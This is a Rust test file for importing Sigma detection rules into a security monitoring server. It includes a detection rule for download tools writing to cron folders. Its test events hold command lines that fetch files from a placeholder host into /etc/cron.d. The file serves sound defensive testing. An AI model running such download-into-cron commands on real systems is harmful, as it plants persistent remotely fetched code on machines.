//! Import of Sigma rules: preview, drafts, and a detection once a draft is
//! switched on. The rules were written for this test.

mod pipeline_common;

use ilios_core::event::ProcessInfo;
use ilios_core::{Event, EventCategory};
use pipeline_common::*;
use reqwest::StatusCode;
use serde_json::{Value, json};

/// The first names no product: the test agent has the system the tests run on.
const TWO_RULES: &str = r"title: Scheduled Job Written by a Download Tool
id: 0b1f7f60-3f0c-4a51-8b0e-6d7f5f1f2a01
description: A download tool is started with a cron folder as target.
author: ILIOS tests
tags:
    - attack.persistence
    - attack.t1053.003
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith:
            - '/curl'
            - '/wget'
        CommandLine|contains: '/etc/cron'
    filter:
        User: 'backup'
    condition: selection and not filter
level: high
---
title: Too Many Failed Logons
id: 0b1f7f60-3f0c-4a51-8b0e-6d7f5f1f2a02
logsource:
    product: windows
    service: security
detection:
    selection:
        EventID: 4625
    condition: selection | count() by IpAddress > 10
level: medium
";
const RULE_ID: &str = "sigma-0b1f7f60-3f0c-4a51-8b0e-6d7f5f1f2a01";

fn curl(cmdline: &str) -> Event {
    let mut e = Event::new("linux.process", EventCategory::Process, "process_start");
    e.process = Some(ProcessInfo {
        exe: Some("/usr/bin/curl".into()),
        cmdline: Some(cmdline.into()),
        user: Some("root".into()),
        ..Default::default()
    });
    e
}

/// The tests of this file run at the same time and share the one conversion
/// slot of the process; a client that finds it busy tries again.
async fn sigma(c: &Client, what: &str, body: Value) -> (StatusCode, Value) {
    wait_for(20, "a free conversion slot", || async {
        let (s, b) = c.post(&format!("/rules/sigma/{what}"), body.clone()).await;
        (s != StatusCode::TOO_MANY_REQUESTS).then_some((s, b))
    })
    .await
}

#[tokio::test]
async fn preview_import_and_use() {
    let Some(srv) = TestServer::start().await else { return };
    let admin = srv.admin().await;
    let body = json!({ "files": [{ "name": "two.yml", "content": TWO_RULES }, { "name": "again.yml", "content": TWO_RULES.split("---").next() }] });

    let (s, p) = sigma(&admin, "preview", body.clone()).await;
    assert_eq!(s, StatusCode::OK, "{p}");
    assert_eq!(p["counts"], json!({ "ready": 1, "refused": 1, "duplicate": 1 }), "{p}");
    let (first, second) = (&p["items"][0], &p["items"][1]);
    assert_eq!((first["rule_id"].clone(), first["line"].clone(), first["file"].clone()), (json!(RULE_ID), json!(1), json!("two.yml")));
    assert!(first["yaml"].as_str().unwrap().contains("process.exe|endswith"), "{first}");
    assert_eq!((second["yaml"].clone(), second["rule_id"].clone()), (Value::Null, Value::Null));
    let problem = &second["problems"][0];
    assert!(problem["message"].as_str().unwrap().contains("aggregations"), "{problem}");
    assert_eq!(problem["line"], 29);
    assert_eq!(admin.get(&format!("/rules/{RULE_ID}")).await.0, StatusCode::NOT_FOUND, "a preview stores nothing");

    // the preview is valid rule source by itself
    let (s, v) = admin.post("/rules/validate", json!({ "yaml": first["yaml"] })).await;
    assert_eq!((s, v["valid"].clone()), (StatusCode::OK, json!(true)), "{v}");

    // reading rules is enough for a preview, not for an import
    let viewer = srv.user(&admin, "guest", "viewer").await;
    assert_eq!(sigma(&viewer, "preview", body.clone()).await.0, StatusCode::OK);
    assert_eq!(sigma(&viewer, "import", body.clone()).await.0, StatusCode::FORBIDDEN);

    let mut other = body.clone();
    other["rule_ids"] = json!(["sigma-something-else"]);
    let (_, r) = sigma(&admin, "import", other).await;
    assert_eq!(r["counts"], json!({ "skipped": 2, "refused": 1 }), "{r}");

    let (s, r) = sigma(&admin, "import", body.clone()).await;
    assert_eq!(s, StatusCode::OK, "{r}");
    assert_eq!(r["counts"], json!({ "imported": 1, "refused": 1, "duplicate": 1 }), "{r}");
    let (_, rule) = admin.get(&format!("/rules/{RULE_ID}")).await;
    assert_eq!((rule["enabled"].clone(), rule["source"].clone()), (json!(false), json!("custom")), "{rule}");
    assert!(audit_actions(&srv).await.contains(&"rule.import".to_string()));

    // a draft detects nothing; switched on, it does
    let mut a = enroll(&srv, &admin, None, "sigma-01").await;
    a.send(&[curl("curl -o /etc/cron.d/a http://192.0.2.1/a")]).await;
    processed(&admin, 1).await;
    let hits = || async { admin.get(&format!("/detections?rule_id={RULE_ID}")).await.1["items"].as_array().map_or(0, Vec::len) };
    assert_eq!(hits().await, 0);
    assert_eq!(admin.post(&format!("/rules/{RULE_ID}/enable"), json!({})).await.0, StatusCode::OK);
    a.send(&[curl("curl -o /etc/cron.d/b http://192.0.2.1/b"), curl("curl http://192.0.2.1/c")]).await;
    wait_for(20, "the detection", || async { (hits().await == 1).then_some(()) }).await;

    // a second import leaves the rule and its state alone
    let (_, r) = sigma(&admin, "import", body).await;
    assert_eq!(r["counts"], json!({ "exists": 1, "refused": 1, "duplicate": 1 }), "{r}");
    assert_eq!(admin.get(&format!("/rules/{RULE_ID}")).await.1["enabled"], json!(true));
}

#[tokio::test]
async fn limits_and_unusable_input() {
    let Some(srv) = TestServer::start().await else { return };
    let admin = srv.admin().await;
    for (body, status) in [
        (json!({ "files": [] }), StatusCode::UNPROCESSABLE_ENTITY),
        (json!({ "files": vec![json!({ "content": "" }); 501] }), StatusCode::UNPROCESSABLE_ENTITY),
        (
            json!({ "files": [{ "content": "---\na: 1\n".repeat(600) }, { "content": "---\na: 1\n".repeat(600) }] }),
            StatusCode::UNPROCESSABLE_ENTITY,
        ),
        (json!({ "files": [{ "content": "x".repeat(3_000_000) }] }), StatusCode::PAYLOAD_TOO_LARGE),
    ] {
        let (s, b) = sigma(&admin, "preview", body).await;
        assert_eq!(s, status, "{b}");
    }
    let (s, b) = sigma(&admin, "preview", json!({ "files": [{ "content": "\u{0}\u{1}: [" }, { "content": "" }] })).await;
    assert_eq!(s, StatusCode::OK, "{b}");
    assert_eq!(b["counts"], json!({ "refused": 2 }), "{b}");
}
